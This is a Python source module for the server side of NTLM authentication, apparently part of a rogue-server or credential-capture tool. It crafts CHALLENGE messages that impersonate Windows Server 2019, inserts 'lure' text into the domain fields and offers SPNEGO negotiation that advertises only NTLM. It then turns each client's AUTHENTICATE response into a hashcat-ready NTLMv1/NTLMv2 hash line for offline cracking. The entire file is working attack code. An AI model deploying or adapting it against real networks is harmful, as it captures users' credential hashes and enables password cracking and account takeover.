# SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0
"""Server side of NTLM: build a CHALLENGE (with the lure in AV pairs), parse AUTHENTICATE into a hashcat line."""
import os, struct, time

from . import ber

SIGNATURE = b"NTLMSSP\x00"
# UNICODE|REQUEST_TARGET|NTLM|ALWAYS_SIGN|TARGET_TYPE_DOMAIN|EXTENDED_SESSIONSECURITY|TARGET_INFO|VERSION|128|56
BASE_FLAGS = 0x1 | 0x4 | 0x200 | 0x8000 | 0x10000 | 0x80000 | 0x800000 | 0x2000000 | 0x20000000 | 0x80000000
ECHO_FLAGS = 0x10 | 0x20 | 0x40000000            # SIGN, SEAL, KEY_EXCH: granted only if the client asked
VERSION = bytes([10, 0]) + struct.pack("<H", 17763) + b"\x00\x00\x00\x0f"   # Windows Server 2019
OID_NTLM = bytes.fromhex("060a2b0601040182370202" "0a")
OID_SPNEGO = bytes.fromhex("06062b0601050502")


def filetime(t=None):
    return int(((t or time.time()) + 11644473600) * 10_000_000)


def find(buf):
    """Locate an NTLMSSP message inside a raw/SPNEGO/CredSSP buffer."""
    i = buf.find(SIGNATURE)
    return None if i < 0 else buf[i:]


def msg_type(msg):
    return struct.unpack_from("<I", msg, 8)[0] if msg and len(msg) >= 12 else None


def challenge(info, client_flags=0):
    """info: netbios_domain, hostname, dns_domain, dns_hostname, dns_tree -> (CHALLENGE bytes, server_challenge)."""
    srv = os.urandom(8)
    flags = BASE_FLAGS | (client_flags & ECHO_FLAGS)
    u = lambda s: s.encode("utf-16le")
    av = b""
    for aid, val in ((2, u(info["netbios_domain"])), (1, u(info["hostname"])), (4, u(info["dns_domain"])),
                     (3, u(info["dns_hostname"])), (5, u(info["dns_tree"])), (7, struct.pack("<Q", filetime()))):
        av += struct.pack("<HH", aid, len(val)) + val
    av += b"\x00\x00\x00\x00"
    target = u(info["netbios_domain"])
    off = 56
    msg = (SIGNATURE + struct.pack("<I", 2) + struct.pack("<HHI", len(target), len(target), off) +
           struct.pack("<I", flags) + srv + b"\x00" * 8 +
           struct.pack("<HHI", len(av), len(av), off + len(target)) + VERSION + target + av)
    return msg, srv


def _field(msg, at):
    ln, _, off = struct.unpack_from("<HHI", msg, at)
    if off + ln > len(msg):
        raise ValueError("field outside message")
    return msg[off:off + ln]


def parse_auth(msg, server_challenge):
    """AUTHENTICATE -> dict(user, domain, workstation, anonymous, ntlm_version, hashcat)."""
    if len(msg) < 64 or msg_type(msg) != 3:
        raise ValueError("not an NTLM AUTHENTICATE")
    lm, nt = _field(msg, 12), _field(msg, 20)
    flags = struct.unpack_from("<I", msg, 60)[0]
    dec = (lambda b: b.decode("utf-16le", "replace")) if flags & 1 else (lambda b: b.decode("latin-1"))
    domain, user, ws = dec(_field(msg, 28)), dec(_field(msg, 36)), dec(_field(msg, 44))
    out = {"user": user, "domain": domain, "workstation": ws, "anonymous": not user and len(nt) == 0}
    ch = server_challenge.hex()
    if len(nt) > 24:
        out["ntlm_version"] = "NTLMv2"
        out["hashcat"] = "%s::%s:%s:%s:%s" % (user, domain, ch, nt[:16].hex(), nt[16:].hex())
    elif len(nt) == 24:
        out["ntlm_version"] = "NTLMv1"
        out["hashcat"] = "%s::%s:%s:%s:%s" % (user, domain, lm.hex(), nt.hex(), ch)
    return out


def nt_response(msg):
    """The NtChallengeResponse of an AUTHENTICATE (b"" if absent or malformed)."""
    try:
        return _field(msg, 20)
    except (struct.error, ValueError, IndexError):
        return b""


def spnego_init():
    """NegTokenInit advertising NTLMSSP only (SMB2 NEGOTIATE security buffer)."""
    mechs = ber.enc(0xA0, ber.seq(OID_NTLM))
    return ber.enc(0x60, OID_SPNEGO + ber.enc(0xA0, ber.seq(mechs)))


def spnego_resp(state, token=None):
    """NegTokenResp: state 0 accept-completed, 1 accept-incomplete, 2 reject."""
    body = ber.enc(0xA0, ber.enc(0x0A, bytes([state])))
    if state == 1:
        body += ber.enc(0xA1, OID_NTLM)
    if token:
        body += ber.enc(0xA2, ber.octets(token))
    return ber.enc(0xA1, ber.seq(body))


def target_info(ctx_org, lure_text):
    o = ctx_org
    return {"netbios_domain": o["netbios_domain"], "hostname": o["hostname"],
            "dns_domain": lure_text, "dns_hostname": "%s.%s" % (o["hostname"].lower(), o["dns_domain"]),
            "dns_tree": o["dns_domain"]}
